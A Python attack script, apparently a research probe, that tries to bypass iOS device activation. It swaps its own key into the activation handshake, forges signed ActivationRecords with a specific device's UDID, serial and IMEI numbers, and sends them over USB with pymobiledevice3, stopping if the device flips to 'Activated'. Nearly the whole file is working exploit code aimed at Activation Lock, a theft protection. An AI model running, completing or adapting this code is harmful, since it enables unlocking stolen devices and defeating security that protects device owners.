"""Crafted-record probe run #4 -- FORGED HANDSHAKE matrix (key-substitution).

Hypothesis (static, gate59-68): the ARS verify key lives in the DRM session
and is populated by handleSessionResponse: -- which performs NO signature or
cert validation on the 4-key handshake plist (serverKP / HandshakeResponse
Message / SUInfo / FDRBlob).  The client supplies those bytes itself via
CreateTunnel1ActivationInfoRequest.  Therefore substituting OUR serverKP
(03 || x32 || y32 || c20, our P-256 public point) into the handshake makes
the session's verify key ours -> ARS verifiable with our private key.

Run #3 established the baseline: handshaken session + any ARS -> -15
'Failed to verify message signature' with status -42928 (verify ran, key
mismatch), -42901 (no key material), -42023 (empty).

Matrix (FRESH session per case):
  1 real+rand      real drmHandshake, ARS=256B rand      -> expect -42928 (baseline)
  2 real+ecder     real handshake, ARS=ECDSA-P256-SHA256  -> expect -42928 (key wrong, alg same)
  3 swap+ecder     real handshake w/ serverKP=OURS, ARS=ECDSA ours  -> THE test
  4 swap+ecraw     same, raw r||s signature encoding
  5 swap+ecsha1    same, SHA1 digest (repo Layer-4 variant)
  6 forge+ecder    all 4 keys synthetic (HRM/SUInfo/FDRBlob sizes matched)
                   -> isolates HRM-dependence; watch CreateTunnel1
                      ActivationInfoRequest status for -42901/-15

Oracle per case: the CreateTunnel1ActivationInfoRequest response's echoed
serverKP == our bytes?  Then ARS error code; ActivationState/BrickState
two-channel after every case.

Evidence: lab/snapshots/record-craft4-<stamp>.json
"""
from __future__ import annotations

import asyncio
import base64
import datetime as dt
import hashlib
import json
import os
import pathlib
import plistlib
import sys

LIB = pathlib.Path(
    r"C:\Users\Xe0n0\Downloads\Compressed\skip reaserch"
    r"\ios-activation-protocol-notes-main\ios-activation-protocol-notes-main\scripts\lib"
)
sys.path.insert(0, str(LIB))

import requests  # noqa: E402
from cryptography import x509  # noqa: E402
from cryptography.hazmat.primitives import hashes, serialization  # noqa: E402
from cryptography.hazmat.primitives.asymmetric import ec, padding  # noqa: E402
from pymobiledevice3.lockdown import create_using_usbmux  # noqa: E402

import activation as act  # noqa: E402

UDID = os.environ.get("TARGET_UDID", "00008101-001A20C201FA001E")
SERIAL = os.environ.get("TARGET_SERIAL", "QRPFW54KG9")
IMEI1 = os.environ.get("TARGET_IMEI", "353361732117998")
IMEI2 = os.environ.get("TARGET_IMEI2", "353361732233928")
MEID = os.environ.get("TARGET_MEIF", "35336173211799")

LAB = pathlib.Path(__file__).resolve().parents[1]
SNAP = LAB / "snapshots"
LOGS = LAB / "logs"

# newest captured real handshake body (XML plist, 4 keys)
def newest_handshake_path() -> pathlib.Path:
    cands = sorted(LOGS.glob("hs-resp-*.bin"))
    if not cands:
        raise SystemExit("no captured handshake body (run capture_handshake.py)")
    return cands[-1]


def newest_handshake() -> bytes:
    return newest_handshake_path().read_bytes()


# ---- our key material --------------------------------------------------
EC_KEY = ec.generate_private_key(ec.SECP256R1())
EC_PRIV = EC_KEY
EC_PUB = EC_KEY.public_key().public_numbers()
KP_X = EC_PUB.x.to_bytes(32, "big")
KP_Y = EC_PUB.y.to_bytes(32, "big")
KP_C = hashlib.sha1(KP_X + KP_Y).digest()          # 20 B guess for the C field
OUR_SERVER_KP = b"\x03" + KP_X + KP_Y + KP_C       # 85 B, live shape

RSA_KEY, RSA_CERT_DER = act.rsa_key_and_cert()


def to_pem(der: bytes) -> bytes:
    return x509.load_der_x509_certificate(der).public_bytes(serialization.Encoding.PEM)


def sign_ecdsa(data: bytes, *, raw: bool, sha=hashes.SHA256()) -> bytes:
    sig = EC_PRIV.sign(data, ec.ECDSA(sha))
    if not raw:
        return sig
    # raw r||s (64 B) from DER
    from cryptography.hazmat.primitives.asymmetric.utils import decode_dss_signature
    r, s = decode_dss_signature(sig)
    return r.to_bytes(32, "big") + s.to_bytes(32, "big")


async def readback(ld) -> tuple[str, str, str]:
    await asyncio.sleep(1.2)
    state = str(await ld.get_value(key="ActivationState"))
    brick = str(await ld.get_value(key="BrickState"))
    ma = await act.command(ld, "GetActivationStateRequest")
    ma_state = str(ma.get("Value", ma))
    return state, brick, ma_state


def make_record(randomness: str, imei: str, imei2: str, meid: str, serial: str) -> bytes:
    token = {
        "SerialNumber": serial,
        "UniqueDeviceID": UDID,
        "ActivationRandomness": randomness or "00000000-0000-0000-0000-000000000000",
        "InternationalMobileEquipmentIdentity": imei,
    }
    if imei2:
        token["InternationalMobileEquipmentIdentity2"] = imei2
    if meid:
        token["MobileEquipmentIdentifier"] = meid
    token_bytes = plistlib.dumps(token, fmt=plistlib.FMT_BINARY)
    xml_bytes = plistlib.dumps(token, fmt=plistlib.FMT_XML)
    signature = RSA_KEY.sign(token_bytes, padding.PKCS1v15(), hashes.SHA256())
    record = {
        "AccountToken": token_bytes,
        "AccountTokenXML": xml_bytes,
        "AccountTokenSignature": signature,
        "AccountTokenCertificate": to_pem(RSA_CERT_DER),
        "DeviceCertificate": to_pem(RSA_CERT_DER),
        "SerialNumber": serial,
        "UniqueDeviceID": UDID,
        "LDActivationVersion": 2,
        "ActivationRandomness": token["ActivationRandomness"],
        "InternationalMobileEquipmentIdentity": imei,
    }
    if imei2:
        record["InternationalMobileEquipmentIdentity2"] = imei2
    if meid:
        record["MobileEquipmentIdentifier"] = meid
    return plistlib.dumps({"ActivationRecord": record}, fmt=plistlib.FMT_BINARY)


async def get_session_info(ld) -> dict | None:
    resp = await act.command(ld, "CreateTunnel1SessionInfoRequest")
    value = resp.get("Value")
    if not isinstance(value, dict):
        print("  session info refused:", act.innermost(resp))
        return None
    return value


def forge_handshake(real: dict, mode: str) -> bytes:
    """mode: 'swap' = real 3 keys + our serverKP; 'forge' = all synthetic."""
    if mode == "swap":
        d = dict(real)
        d["serverKP"] = OUR_SERVER_KP
    else:
        d = {
            "serverKP": OUR_SERVER_KP,
            "HandshakeResponseMessage": b"\x02" + os.urandom(507),  # 508 B, starts 02
            "SUInfo": os.urandom(121),
            "FDRBlob": os.urandom(32),
        }
    return plistlib.dumps(d, fmt=plistlib.FMT_XML)


async def run_case(ld, label: str, *, hs_mode: str, ars_mode: str, note: str,
                   real_hs: bytes) -> dict:
    out: dict = {"label": label, "note": note, "hs_mode": hs_mode,
                 "ars_mode": ars_mode}
    print(f"\n--- {label}  ({note})")

    sess_value = await get_session_info(ld)
    if sess_value is None:
        out["error"] = "session info refused"
        return out

    # handshake bytes: real fresh POST or forged
    if hs_mode == "real":
        r = requests.post(
            act.DRM_URL,
            data=plistlib.dumps(sess_value),
            headers={"Content-Type": "application/x-apple-plist",
                     "Accept": "application/xml", "User-Agent": act.USER_AGENT,
                     "Expect": "100-continue"},
            timeout=30,
        )
        if r.status_code != 200 or not r.content:
            out["error"] = f"drmHandshake HTTP {r.status_code}"
            print("  handshake failed:", out["error"])
            return out
        hs_bytes = r.content
        real = plistlib.loads(hs_bytes)
    else:
        real = plistlib.loads(real_hs)
        hs_bytes = forge_handshake(real, hs_mode)

    info = await act.command(ld, "CreateTunnel1ActivationInfoRequest", hs_bytes)
    out["info_error"] = act.innermost(info) if "Error" in info else None
    value_out = info.get("Value") if isinstance(info.get("Value"), dict) else {}
    echoed_kp = value_out.get("serverKP")
    out["serverKP_echo_is_ours"] = (echoed_kp == OUR_SERVER_KP)
    out["serverKP_echo_len"] = len(echoed_kp) if isinstance(echoed_kp, bytes) else None
    print(f"  hs={hs_mode} info_err={out['info_error']} "
          f"echo_is_ours={out['serverKP_echo_is_ours']} echo_len={out['serverKP_echo_len']}")
    if "Error" in info:
        out["innermost"] = f"INFO-FAIL: {out['info_error']}"
        state, brick, ma = await readback(ld)
        out.update(activation_state=state, brick_state=brick, ma_state=ma)
        return out

    randomness = None
    try:
        inner = plistlib.loads(value_out["ActivationInfoXML"])
        randomness = inner["ActivationRequestInfo"]["ActivationRandomness"]
        bb = inner.get("BasebandRequestInfo", {}) or {}
    except Exception:  # noqa: BLE001
        inner, bb = {}, {}

    def pick(name, fallback):
        v = bb.get(name) or fallback
        if isinstance(v, (bytes, bytearray)):
            v = v.decode("utf-8", "replace")
        return v or ""

    imei = pick("InternationalMobileEquipmentIdentity", IMEI1)
    imei2 = pick("InternationalMobileEquipmentIdentity2", IMEI2)
    meid = pick("MobileEquipmentIdentifier", MEID)
    serial = (inner.get("DeviceID", {}) or {}).get("SerialNumber") or SERIAL

    value_bytes = make_record(randomness, imei, imei2, meid, serial)
    payload: dict = {"Command": "HandleActivationInfoWithSessionRequest",
                     "Value": value_bytes}

    if ars_mode == "rand256":
        ars = base64.b64encode(os.urandom(256)).decode()
    elif ars_mode == "ecder":
        ars = base64.b64encode(sign_ecdsa(value_bytes, raw=False)).decode()
    elif ars_mode == "ecraw":
        ars = base64.b64encode(sign_ecdsa(value_bytes, raw=True)).decode()
    elif ars_mode == "ecsha1":
        ars = base64.b64encode(
            sign_ecdsa(value_bytes, raw=False, sha=hashes.SHA1())).decode()
    elif ars_mode == "rsasha256":
        ars = base64.b64encode(
            RSA_KEY.sign(value_bytes, padding.PKCS1v15(), hashes.SHA256())).decode()
    else:
        ars = None
    if ars is not None:
        payload["ActivationResponseHeaders"] = {"ARS": ars}

    out["value_len"] = len(value_bytes)
    result = await act.send(ld, payload)
    out["innermost"] = act.innermost(result)
    out["raw"] = repr(result)[:1500]
    print(f"    innermost: {out['innermost']}")
    print(f"    raw: {out['raw'][:300]}")

    state, brick, ma_state = await readback(ld)
    out.update(activation_state=state, brick_state=brick, ma_state=ma_state)
    print(f"    readback: AS={state} BS={brick} MA={ma_state}")
    return out


async def main() -> int:
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    ld = await create_using_usbmux(serial=UDID, connection_type="USB")
    real_hs = newest_handshake()
    report: dict = {
        "generated": stamp,
        "udid_suffix": UDID[-8:],
        "real_handshake": newest_handshake_path().name,
        "our_serverKP_hex": OUR_SERVER_KP.hex(),
        "start_state": {},
    }
    try:
        report["start_state"] = {
            "ActivationState": await ld.get_value(key="ActivationState"),
            "BrickState": await ld.get_value(key="BrickState"),
        }
        print("start:", report["start_state"])

        cases = [
            dict(label="1 real+rand256", hs_mode="real", ars_mode="rand256",
                 note="baseline: expect -42928 (run#3 case3)"),
            dict(label="2 real+ecder", hs_mode="real", ars_mode="ecder",
                 note="real KP + our ECDSA: expect -42928 (key wrong)"),
            dict(label="3 swap+ecder", hs_mode="swap", ars_mode="ecder",
                 note="OUR serverKP + our ECDSA: THE test"),
            dict(label="4 swap+ecraw", hs_mode="swap", ars_mode="ecraw",
                 note="raw r||s encoding"),
            dict(label="5 swap+ecsha1", hs_mode="swap", ars_mode="ecsha1",
                 note="SHA1 digest variant"),
            dict(label="6 forge+ecder", hs_mode="forge", ars_mode="ecder",
                 note="all 4 keys synthetic: isolates HRM dependence"),
        ]
        report["cases"] = []
        for case in cases:
            res = await run_case(ld, real_hs=real_hs, **case)
            report["cases"].append(res)
            if res.get("activation_state") in ("Activated", "FactoryActivated"):
                print(f"\n>>> STATE FLIP: {res['activation_state']}")
                break
            if res.get("innermost") == "NO ERROR":
                print("\n>>> NO ERROR but state unchanged — inspect raw")
                break

        report["end_state"] = {
            "ActivationState": await ld.get_value(key="ActivationState"),
            "BrickState": await ld.get_value(key="BrickState"),
        }
    finally:
        try:
            await ld.close()
        except Exception:  # noqa: BLE001
            pass

    SNAP.mkdir(parents=True, exist_ok=True)
    path = SNAP / f"record-craft4-{stamp}.json"
    path.write_text(json.dumps(report, indent=2, default=str), encoding="utf-8")
    print(f"\nevidence: {path}")
    print("end:", report.get("end_state"))
    return 0


if __name__ == "__main__":
    raise SystemExit(asyncio.run(main()))
